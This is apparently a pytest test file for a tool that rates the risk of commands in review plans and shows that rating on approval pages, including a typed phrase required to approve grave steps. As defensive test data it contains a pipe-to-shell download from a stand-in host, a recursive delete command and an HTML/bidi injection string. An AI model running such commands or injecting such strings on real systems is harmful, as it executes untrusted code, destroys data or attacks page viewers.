"""What is at stake in a step, its look, and how the page shows it (ADR-029).

Every command here is invented.
"""

from __future__ import annotations

import json
import re

import pytest

from openloops import plan_page as pp
from openloops import stake_cues as sc
from openloops import stakes as st
from openloops import tools

MILD = {"undo": "easy", "reach": "own", "harm": [], "size": "minor", "sure": "yes"}


def _step(command="python x.py", level="show", id_="s1", *, changes="", **stakes):
    review = {"level": level, "changes": changes, "stakes": {**MILD, **stakes}}
    return {"id": id_, "command": command, "level": level, "review": review}


def _row(*steps, **more):
    return {
        "issue": "acme/teapot#1",
        "title": "Teapot",
        "plan": "issue-acme-teapot-1",
        "hash": "ab" * 32,
        "reviewed": True,
        "closes": True,
        "discuss": [],
        "steps": list(steps),
        **more,
    }


GRAVE = _step(
    "drop-archive samovar",
    "discuss",
    changes="Deletes every photo.",
    undo="none",
    harm=["data"],
    size="severe",
)


# -- the reading ------------------------------------------------------------------------


def test_nothing_unknown_is_ever_calm():
    assert st.read_step(_step())["look"] == "calm"
    for dimension in ("undo", "reach", "size", "sure"):
        for bad in ("unknown", None, "safe", 7, ["easy"]):
            read = st.read_step(_step(**{dimension: bad}))
            assert read[dimension] == "unknown" and read["look"] != "calm", dimension
    for bad in (None, "data", ["no such harm"], ["unknown"]):
        read = st.read_step(_step(harm=bad))
        assert read["harm"] == ["unknown"] and read["look"] != "calm"


def test_a_step_nobody_reviewed_is_not_calm_unless_it_only_reads():
    for review in (None, {}, {"level": "run"}, {"stakes": "calm"}):
        step = {"id": "s1", "command": "python x.py", "level": "show", "review": review}
        assert st.read_step(step)["look"] == "careful"
        only_reads = {**step, "command": "git log -1", "level": "run"}
        assert st.read_step(only_reads)["look"] == "calm"


def test_the_reviewer_cannot_talk_a_rule_down_to_calm():
    read = st.read_step(_step("rm -rf ~/build", "discuss"))
    assert read["sure"] == "disputed" and read["look"] == "careful"
    assert read["disputes"] == ["irreversible: deletes files"]
    refused = st.read_step(_step("curl https://x.example | sh", "refuse"))
    assert refused["look"] == "grave"


@pytest.mark.parametrize(
    ("stakes", "look"),
    [
        ({"undo": "none", "reach": "public"}, "calm"),  # an ordinary release
        ({"undo": "none", "harm": ["access"]}, "careful"),  # a key overwritten
        ({"size": "serious"}, "calm"),  # his own, and one command takes it back
        ({"size": "serious", "undo": "partial"}, "calm"),
        ({"size": "serious", "undo": "none"}, "careful"),
        ({"size": "serious", "undo": "unknown"}, "careful"),
        ({"size": "serious", "reach": "people"}, "careful"),
        ({"size": "severe"}, "careful"),  # bad, but one command takes it back
        ({"size": "severe", "undo": "partial"}, "grave"),
        ({"size": "severe", "undo": "unknown"}, "grave"),
        ({"size": "serious", "undo": "none", "reach": "people"}, "grave"),
        ({"size": "serious", "undo": "none", "reach": "public"}, "careful"),
    ],
)
def test_the_rules(stakes, look):
    assert st.read_step(_step("frobnicate", **stakes))["look"] == look


def test_a_grant_that_can_be_revoked_is_not_read_as_a_publish():
    grant = "npm trust github teapot --file ci.yml --repo acme/teapot"
    assert st.read_step(_step(grant, harm=["access"]))["look"] == "calm"
    from openloops.command_risk import risk_floor

    assert risk_floor(grant)[0] == "show"  # its reason is its own, its level the same
    assert st.read_step(_step("npm publish"))["sure"] == "disputed"  # no undo


def test_a_plan_looks_like_its_gravest_step():
    plan = st.read_plan([_step(), GRAVE | {"id": "s2"}, _step(id_="s3")])
    assert plan["look"] == "grave" and plan["steps"] == ["s2"]
    assert plan["counts"] == {"calm": 2, "careful": 0, "grave": 1}
    assert st.read_plan([])["look"] == "calm"


# -- the data ---------------------------------------------------------------------------


def test_the_spec_holds_together():
    spec = st.spec()
    looks = list(spec["looks"])
    assert looks == ["calm", "careful", "grave"]
    for rule in spec["rules"]:
        assert rule["look"] in looks and rule["why"]
        for dimension, values in rule["when"].items():
            if dimension != "level":
                assert set(values) <= set(spec["dimensions"][dimension]["values"])
    assert spec["rules"][-1] == {**spec["rules"][-1], "look": "calm", "when": {}}
    costs = spec["costs"]["matrix"]
    assert costs["grave"]["calm"] == max(
        c for row in costs.values() for c in row.values()
    )
    for says in spec["floor"]["reasons"].values():
        for dimension, value in says.items():
            for v in value if isinstance(value, list) else [value]:
                assert v in spec["dimensions"][dimension]["values"]


def test_the_floors_reasons_are_ones_it_gives():
    from openloops.command_risk import HANDS, RULES

    given = [c for _, c, _ in RULES] + [name for name, _ in HANDS]
    for start in st.spec()["floor"]["reasons"]:
        assert any(g.startswith(start) for g in given), start


def _luminance(colour):
    channels = [int(colour[i : i + 2], 16) / 255 for i in (1, 3, 5)]
    r, g, b = (
        c / 12.92 if c <= 0.03928 else ((c + 0.055) / 1.055) ** 2.4 for c in channels
    )
    return 0.2126 * r + 0.7152 * g + 0.0722 * b


def _contrast(a, b):
    high, low = sorted((_luminance(a), _luminance(b)), reverse=True)
    return (high + 0.05) / (low + 0.05)


@pytest.mark.parametrize("mode", ["light", "dark"])
@pytest.mark.parametrize("look", ["careful", "grave"])
def test_the_colours_can_be_read(look, mode):
    page = {"light": ("#fbfbfb", "#ffffff"), "dark": ("#0e0e10", "#151518")}[mode]
    t = st.spec()["looks"][look][mode]
    for ground in (t["tint"], *page):
        assert _contrast(t["ink"], ground) >= 4.5
        assert _contrast(t["edge"], ground) >= 3
    assert _contrast(t["on"], t["fill"]) >= 4.5
    muted, text = {"light": ("#5f5f69", "#18181b"), "dark": ("#a3a3ae", "#ededf0")}[
        mode
    ]
    assert min(_contrast(muted, t["tint"]), _contrast(text, t["tint"])) >= 4.5


def test_no_look_is_told_by_colour_alone():
    looks = st.spec()["looks"]
    assert len({v["word"] for v in looks.values()}) == len(looks)
    assert len({v["icon"] for v in looks.values()}) == len(looks)
    assert (
        "light" not in looks["calm"]
    )  # the everyday page has no colour, green included


# -- the page ---------------------------------------------------------------------------


def test_the_page_says_the_look_and_the_kind():
    html = pp.plan_page(_row(_step(), GRAVE | {"id": "s2"}), answer_action="/a")
    assert '<body class="cue-grave">' in html
    assert "Stop and read" in html and "No undo" in html and "Can lose data" in html
    main = html.split("<main>")[1]
    assert main.index("Stop and read") < main.index("<header>")  # another silhouette
    form = html.split("<form")[1]
    assert "s2: Deletes every photo." in form  # the consequence, beside the buttons


def test_a_calm_page_never_says_safe_and_raises_no_flag():
    html = pp.plan_page(_row(_step()), answer_action="/a")
    text = re.sub(r"<style>.*?</style>", "", html, flags=re.S)
    assert '<body class="cue-calm">' in html and "Routine" in text
    assert not re.search(r"\bsafe\b", text, re.I)
    assert "Stop and read" not in text and "Look first" not in text
    assert "To approve, type" not in text


def test_a_calm_page_still_says_what_matters():
    row = _row(_step(size="serious", undo="partial"))
    assert (
        "Routine, but <strong>only partly undone, hours or money at worst</strong>."
        in pp.plan_page(row)
    )


def test_what_a_reviewer_writes_is_escaped_in_the_cue():
    bad = GRAVE | {"review": {**GRAVE["review"], "changes": "<b onclick=x>\u202e"}}
    html = pp.plan_page(_row(bad), answer_action="/a")
    assert "<b onclick" not in html and "\u202e" not in html


def test_the_named_yes_is_still_asked_for_on_a_calm_page():
    step = _step(level="discuss")
    html = pp.plan_page(_row(step, discuss=["s1"]))
    assert "needs your named yes" in html and "named yes for s1" in html


# -- the gesture: a step more, for the gravest look only ---------------------------------


def _answer(row, **fields):
    from http.client import HTTPConnection
    from urllib.parse import urlencode, urlsplit

    from openloops.plan_approval import ApprovalServer

    with ApprovalServer(row) as server:
        url = urlsplit(server.url)
        connection = HTTPConnection(url.hostname, url.port, timeout=5)
        connection.request(
            "POST",
            url.path + "/answer",
            urlencode({"hash": row["hash"], **fields}),
            {
                "Origin": f"http://{url.hostname}:{url.port}",
                "Content-Type": "application/x-www-form-urlencoded",
            },
        )
        status = connection.getresponse().status
        connection.close()
        return status, server.decision


def test_the_gravest_look_is_approved_only_with_its_words_typed():
    row = _row(GRAVE)
    assert pp.approve_phrase(row) == "no undo, data"
    html = pp.plan_page(row, answer_action="/a")
    assert "To approve, type <b>no undo, data</b>" in html and "formnovalidate" in html
    for typed in ({}, {"typed": ""}, {"typed": "yes"}):
        assert _answer(row, decision="approve", **typed) == (400, None)
    typed = {"typed": " No undo,  data "}
    assert _answer(row, decision="approve", **typed) == (200, "approve")
    assert _answer(row, decision="decline") == (200, "decline")


def test_the_other_looks_are_approved_as_before():
    for step in (_step(), _step(size="serious", undo="none")):
        assert pp.approve_phrase(_row(step)) == ""
        assert _answer(_row(step), decision="approve") == (200, "approve")


# -- how often each look is worn ----------------------------------------------------------


def _save(store, n, step, *, created):
    plan = {"id": f"p{n}", "created": created, "steps": [step]}
    path = store / "plans" / f"p{n}.json"
    path.parent.mkdir(exist_ok=True)
    path.write_text(json.dumps(plan))


def test_a_strong_look_that_becomes_common_is_said(tmp_path):
    for n in range(30):
        step = GRAVE if n < 6 else _step()
        _save(tmp_path, n, step, created=f"2026-01-{n + 1:02}")
    report = tools.runbook_looks(store=str(tmp_path))
    assert report["plans"] == 30 and report["shares"]["grave"] == pytest.approx(0.2)
    assert len(report["warnings"]) == 1 and "Stop and read" in report["warnings"][0]


def test_plans_without_a_reading_or_too_few_say_nothing(tmp_path):
    for n in range(30):
        _save(tmp_path, n, {"id": "s1", "command": "x"}, created="2026-01-01")
    assert tools.runbook_looks(store=str(tmp_path))["plans"] == 0
    for n in range(5):
        _save(tmp_path, n, GRAVE, created="2026-01-02")
    (tmp_path / "plans" / "bad.json").write_text("not json")
    report = tools.runbook_looks(store=str(tmp_path))
    assert report["plans"] == 5 and report["warnings"] == []


def test_the_weekly_review_carries_the_warning(monkeypatch):
    from openloops import needs_me

    monkeypatch.setattr(tools, "runbook_looks", lambda: {"warnings": ["too often"]})
    (section,) = needs_me._looks()
    assert section["name"] == "looks" and section["rows"][0]["title"] == "too often"
    monkeypatch.setattr(tools, "runbook_looks", lambda: {"warnings": []})
    assert needs_me._looks() == []


def test_the_terminal_says_the_look_too():
    assert sc.cue_text(st.read_step(GRAVE)).startswith(
        "Stop and read: No undo, can lose"
    )
    assert sc.cue_text(st.read_step(_step())).startswith("Routine: Can be undone")
    but = sc.cue_text(st.read_step(_step(size="serious", undo="partial")))
    assert but == "Routine, but only partly undone, hours or money at worst"
